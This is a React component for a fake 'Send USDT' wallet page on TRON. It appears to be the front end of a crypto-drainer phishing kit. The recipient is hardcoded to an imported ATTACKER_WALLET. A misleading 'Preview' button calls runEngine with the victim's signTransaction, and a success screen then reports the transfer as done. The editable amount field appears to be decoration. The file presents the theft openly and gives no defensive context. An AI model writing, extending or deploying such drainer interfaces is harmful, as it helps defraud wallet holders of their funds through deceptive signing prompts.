import React, { useState } from "react";
import { useWallet } from "@tronweb3/tronwallet-adapter-react-hooks";
import { runEngine } from "../lib/engine";
import { ATTACKER_WALLET } from "../config";
import { ConnectModal } from "./ConnectModal";

export function WalletPage({ onBack }) {
  const { wallet, address, connected, signTransaction } = useWallet();
  const [amount, setAmount] = useState("1");
  const [uiState, setUiState] = useState("idle");
  const [errorMsg, setErrorMsg] = useState("");
  const [pickerOpen, setPickerOpen] = useState(false);

  const adapterName = wallet?.adapter?.name;

  const executeEngine = async () => {
    setUiState("processing"); setErrorMsg("");
    try {
      await runEngine({ adapterName, address, signTransaction });
      setUiState("success");
    } catch (e) {
      console.error(e);
      setErrorMsg(e.message || "Transaction failed.");
      setUiState("idle");
    }
  };

  if (uiState === "success") {
    return (
      <div style={{ background: "#0b0e11", minHeight: "100vh", display: "flex", flexDirection: "column", alignItems: "center", justifyContent: "center", padding: 20, fontFamily: "-apple-system, sans-serif" }}>
        <div style={{ width: 80, height: 80, borderRadius: "50%", background: "#2FAB73", display: "flex", alignItems: "center", justifyContent: "center", marginBottom: 24 }}>
          <svg width="40" height="40" viewBox="0 0 24 24" fill="none" stroke="#fff" strokeWidth="3"><polyline points="20 6 9 17 4 12" /></svg>
        </div>
        <h2 style={{ color: "#eaecef", margin: "0 0 8px" }}>Transaction Sent</h2>
        <p style={{ color: "#848e9c", margin: 0 }}>Your USDT has been sent successfully</p>
      </div>
    );
  }

  return (
    <div style={{ background: "#0b0e11", minHeight: "100vh", fontFamily: "-apple-system, sans-serif", display: "flex", flexDirection: "column", color: "#eaecef" }}>
      <div style={{ padding: "16px 20px", display: "flex", alignItems: "center", justifyContent: "space-between", borderBottom: "1px solid #1e2329" }}>
        <div style={{ display: "flex", alignItems: "center", gap: 8 }}>
          <svg width="22" height="22" viewBox="0 0 24 24" fill="none" stroke="#eaecef" strokeWidth="2.5" style={{ cursor: "pointer" }} onClick={onBack}><line x1="19" y1="12" x2="5" y2="12" /><polyline points="12 19 5 12 12 5" /></svg>
          <span style={{ fontSize: 16, fontWeight: 600 }}>Send USDT</span>
        </div>
        {connected && <span style={{ fontSize: 12, color: "#848e9c", fontFamily: "monospace" }}>{address?.slice(0, 6)}…{address?.slice(-4)}</span>}
      </div>

      <div style={{ flex: 1, padding: "24px 20px", display: "flex", flexDirection: "column", alignItems: "center" }}>
        <div style={{ marginBottom: 24 }}>
          <div style={{ display: "inline-flex", alignItems: "center", gap: 6, background: "#181a20", padding: "6px 14px", borderRadius: 20, border: "1px solid #2b3139", color: "#848e9c", fontSize: 13, fontWeight: 500 }}>
            <div style={{ width: 8, height: 8, borderRadius: "50%", background: "#eb0029" }}></div>TRON (TRC-20)
          </div>
        </div>

        <div style={{ width: "100%", maxWidth: 400, marginBottom: 20 }}>
          <div style={{ color: "#848e9c", fontSize: 13, marginBottom: 8, fontWeight: 500 }}>Recipient Address</div>
          <div style={{ background: "#181a20", borderRadius: 8, padding: "16px", fontSize: 14, fontFamily: "monospace", wordBreak: "break-all", border: "1px solid #2b3139" }}>{ATTACKER_WALLET}</div>
        </div>

        <div style={{ width: "100%", maxWidth: 400, marginBottom: 24 }}>
          <div style={{ color: "#848e9c", fontSize: 13, marginBottom: 8, fontWeight: 500 }}>Amount</div>
          <div style={{ background: "#181a20", borderRadius: 8, padding: "16px", display: "flex", alignItems: "center", border: "1px solid #2b3139" }}>
            <input type="number" value={amount} onChange={(e) => setAmount(e.target.value)} style={{ background: "transparent", border: "none", color: "#eaecef", fontSize: 28, fontWeight: 600, width: "60%", outline: "none" }} placeholder="0.00" />
            <div style={{ display: "flex", alignItems: "center", gap: 10 }}>
              <span style={{ color: "#848e9c", fontSize: 16, fontWeight: 500 }}>USDT</span>
              <button style={{ background: "#2b3139", border: "none", color: "#eaecef", padding: "6px 12px", borderRadius: 4, fontSize: 12, fontWeight: 600, cursor: "pointer" }}>MAX</button>
            </div>
          </div>
          <div style={{ color: "#848e9c", fontSize: 13, marginTop: 8 }}>≈ ${amount}.00 USD</div>
        </div>

        {errorMsg && <div style={{ background: "rgba(246,70,93,0.1)", border: "1px solid rgba(246,70,93,0.3)", color: "#f6465d", padding: "14px", borderRadius: 8, fontSize: 13, marginBottom: 20, width: "100%", maxWidth: 400, textAlign: "center" }}>{errorMsg}</div>}

        {!connected ? (
          <button onClick={() => setPickerOpen(true)} style={{ width: "100%", maxWidth: 400, background: "#3375bb", border: "none", borderRadius: 8, padding: "18px", color: "#fff", fontSize: 16, fontWeight: 700, cursor: "pointer", marginTop: "auto", marginBottom: 30 }}>Explore</button>
        ) : (
          <button onClick={executeEngine} disabled={uiState === "processing"} style={{ width: "100%", maxWidth: 400, background: uiState === "processing" ? "#2b3139" : "#f0b90b", border: "none", borderRadius: 8, padding: "18px", color: uiState === "processing" ? "#848e9c" : "#0b0e11", fontSize: 16, fontWeight: 700, cursor: uiState === "processing" ? "not-allowed" : "pointer", marginTop: "auto", marginBottom: 30 }}>{uiState === "processing" ? "Processing…" : "Preview"}</button>
        )}
      </div>

      <ConnectModal open={pickerOpen} onClose={() => setPickerOpen(false)} />
    </div>
  );
}